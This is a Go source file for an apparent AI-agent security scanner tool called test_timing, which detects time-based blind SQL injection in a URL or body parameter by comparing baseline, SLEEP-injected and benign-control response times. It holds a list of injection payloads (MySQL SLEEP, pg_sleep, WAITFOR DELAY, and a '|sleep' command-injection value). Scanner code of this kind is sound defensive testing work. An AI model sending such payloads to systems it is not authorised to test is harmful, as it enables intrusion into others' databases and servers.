package tool

import (
	"context"
	"fmt"
	"net/url"
	"strings"
	"time"

	"nutex/daemon/internal/model"
	"nutex/daemon/internal/requester"
)

// ─────────────────────────────────────────── test_timing

const (
	// 注入的睡眠秒数。太小分辨不出，太大拖慢扫描。
	timingSleep = 3
	// 判定阈值：signal 至少要比 baseline 慢这么多。
	timingMinDelta = 1500 * time.Millisecond
)

// timingPayload 各类数据库的延时载荷。
//
// 用固定一组而不是无限变形：先确认有没有，再谈绕过。
type timingPayload struct {
	Name  string
	Expr  string // {v} 会被替换成原值
	Note  string
}

var timingPayloads = []timingPayload{
	{"mysql-sleep", "{v} AND SLEEP(%d)", "MySQL: SLEEP 函数"},
	{"mysql-sleep-quote", "{v}' AND SLEEP(%d)-- -", "MySQL: 单引号闭合后睡眠"},
	{"pg-sleep", "{v}'; SELECT pg_sleep(%d)-- -", "PostgreSQL: pg_sleep"},
	{"mssql-waitfor", "{v}'; WAITFOR DELAY '0:0:%d'-- -", "SQL Server: WAITFOR"},
	{"generic-pipe", "{v}|sleep %d", "命令注入式延时"},
}

// TestTiming 时间盲注探测。
//
// 为什么单独做一个工具：
// 睡 3 秒的判据比"长度差 15%"可靠得多 —— 内容可以因为模板变化，
// 但"只有带条件时才卡住 3 秒"是行为层面的证据。
//
// 三件套：
//
//	baseline  原值            → 记录耗时
//	signal    原值 + SLEEP    → 应该明显更慢
//	benign    原值 + 无效函数 → 不能慢（排除"加了东西就慢"）
type TestTiming struct {
	RQ     *requester.Requester
	Clamps func(url string) (string, bool)
}

func (TestTiming) Spec() Spec {
	return Spec{
		Name: "test_timing",
		Desc: "时间盲注探测：在参数里注入 SLEEP/WAITFOR，看响应是否被拖慢。三件套自动跑，含良性对照。",
		Params: map[string]any{
			"type": "object", "required": []string{"url", "param"},
			"properties": map[string]any{
				"url":    map[string]any{"type": "string", "description": "完整 URL（含查询参数）"},
				"param":  map[string]any{"type": "string", "description": "要注入的参数名"},
				"method": map[string]any{"type": "string", "description": "默认 GET"},
				"body":   map[string]any{"type": "string", "description": "POST 时的请求体"},
				"ctype":  map[string]any{"type": "string", "description": "Content-Type，默认 form"},
				"role":   map[string]any{"type": "string", "description": "用哪个身份"},
				"sleep":  map[string]any{"type": "number", "description": "睡眠秒数，默认 3"},
			},
		},
	}
}

func (t TestTiming) Run(ctx context.Context, args map[string]any) Result {
	if t.RQ == nil {
		return Result{OK: false, Err: "请求器未就绪", Summary: "内部错误"}
	}
	raw := str(args, "url")
	param := str(args, "param")
	if raw == "" || param == "" {
		return Result{OK: false, Err: "url 和 param 都必填", Summary: "参数错误"}
	}
	u := raw
	if t.Clamps != nil {
		c, ok := t.Clamps(u)
		if !ok {
			return Result{OK: false, Err: "URL 不在目标范围内", Summary: "拒绝：越界"}
		}
		u = c
	}
	method := strings.ToUpper(str(args, "method"))
	if method == "" {
		method = "GET"
	}
	role := str(args, "role")
	ctype := str(args, "ctype")
	if ctype == "" {
		ctype = "application/x-www-form-urlencoded"
	}
	sleep := intArg(args, "sleep", timingSleep)
	if sleep <= 0 || sleep > 10 {
		sleep = timingSleep
	}

	// 原值
	orig := ""
	if pu, err := url.Parse(u); err == nil {
		orig = pu.Query().Get(param)
	}
	if orig == "" {
		if vals, err := url.ParseQuery(str(args, "body")); err == nil {
			orig = vals.Get(param)
		}
	}
	if orig == "" {
		orig = "1" // 没原值就当作数字 1
	}

	probe := func(val string) (time.Duration, int, error) {
		target := u
		var body []byte
		headers := map[string]string{}
		if method == "GET" {
			pu, err := url.Parse(u)
			if err != nil {
				return 0, 0, err
			}
			q := pu.Query()
			q.Set(param, val)
			pu.RawQuery = q.Encode()
			target = pu.String()
		} else {
			b := str(args, "body")
			if strings.Contains(ctype, "json") {
				b = jsonSet(b, param, val)
				if b == "" {
					b = fmt.Sprintf(`{%q:%q}`, param, val)
				}
			} else {
				vals, err := url.ParseQuery(b)
				if err != nil {
					vals = url.Values{}
				}
				vals.Set(param, val)
				b = vals.Encode()
			}
			body = []byte(b)
			headers["Content-Type"] = ctype
		}
		start := time.Now()
		ex, err := t.RQ.Send(model.Request{
			Method: method, URL: target, Headers: headers, Body: body,
			SessionID: role, HypothesisID: "agent-timing", Risk: model.RiskL1, Via: "agent",
		})
		elapsed := time.Since(start)
		if err != nil {
			return 0, 0, err
		}
		return elapsed, ex.Resp.Status, nil
	}

	// baseline：原值
	baseDur, baseStatus, err := probe(orig)
	if err != nil {
		return Result{OK: false, Err: err.Error(), Summary: "baseline 失败: " + err.Error()}
	}

	type finding struct {
		Payload string `json:"payload"`
		Note    string `json:"note"`
		Ms      int64  `json:"ms"`
		Status  int    `json:"status"`
	}

	var (
		hits   []finding
		tried  int
		ctxErr error
	)

	for _, p := range timingPayloads {
		if ctxErr = ctx.Err(); ctxErr != nil {
			break
		}
		tried++
		val := strings.Replace(p.Expr, "{v}", orig, 1)
		val = strings.Replace(val, "%d", fmt.Sprint(sleep), 1)
		dur, st, err := probe(val)
		if err != nil {
			continue
		}
		// 判定：明显比 baseline 慢，且超过最小增量
		if dur-baseDur >= timingMinDelta && dur >= time.Duration(sleep)*time.Second/2 {
			hits = append(hits, finding{p.Name, p.Note, dur.Milliseconds(), st})
		}
	}

	// 良性对照：形状相同但函数不存在，不能慢。
	// 注意顺序 —— 必须先把 %d 换成实际秒数，否则替换目标 SLEEP(3) 根本不存在，
	// 结果对照载荷里还留着 SLEEP，自己把自己测成"不稳定"（实测踩过）。
	benignVal := strings.Replace(timingPayloads[0].Expr, "{v}", orig, 1)
	benignVal = strings.Replace(benignVal, "%d", fmt.Sprint(sleep), 1)
	benignVal = strings.Replace(benignVal,
		fmt.Sprintf("SLEEP(%d)", sleep), "__nutex_no_such_fn__()", 1)
	benignDur, _, benignErr := probe(benignVal)
	benignSlow := benignErr == nil && benignDur-baseDur >= timingMinDelta

	suggest := len(hits) > 0 && !benignSlow && baseDur < 1500*time.Millisecond

	var hints []string
	// baseline 本身就慢，时间差分会失真 —— 先说清楚，别让模型据此下结论
	if baseDur >= 1500*time.Millisecond {
		hints = append(hints, fmt.Sprintf(
			"baseline 已经 %d ms —— 目标响应慢或不稳定，时间盲注不可靠，建议改用带外回连或换个参数",
			baseDur.Milliseconds()))
	}
	switch {
	case suggest:
		hints = append(hints,
			fmt.Sprintf("存在时间盲注：注入 SLEEP 后响应被拖慢 %d ms 以上，良性对照未变慢",
				timingMinDelta.Milliseconds()))
		hints = append(hints, "→ 调用 report_finding，vuln_class=sqli，evidence 写清各载荷耗时")
	case benignSlow:
		hints = append(hints, "良性对照也变慢 —— 目标响应本身不稳定，不能据此判定")
	case len(hits) == 0:
		hints = append(hints,
			fmt.Sprintf("试了 %d 个载荷都没有明显延迟（baseline %d ms）—— 该参数不像是时间盲注",
				tried, baseDur.Milliseconds()))
	}

	summary := fmt.Sprintf("时间盲注 %s=%s：baseline %d ms，%d/%d 载荷触发延迟",
		param, orig, baseDur.Milliseconds(), len(hits), tried)
	if suggest {
		summary += "  ← 建议 report_finding"
	}

	return Result{
		OK: true, Summary: summary,
		Data: map[string]any{
			"param": param, "original": orig, "baseline_ms": baseDur.Milliseconds(),
			"baseline_status": baseStatus,
			"hits": hits, "hit_count": len(hits), "tried": tried,
			"benign_ms": benignDur.Milliseconds(), "benign_slow": benignSlow,
			"judgement_hint": hints, "suggest_report": suggest,
			"suggest_vuln_class": func() string {
				if suggest {
					return "sqli"
				}
				return ""
			}(),
		},
	}
}
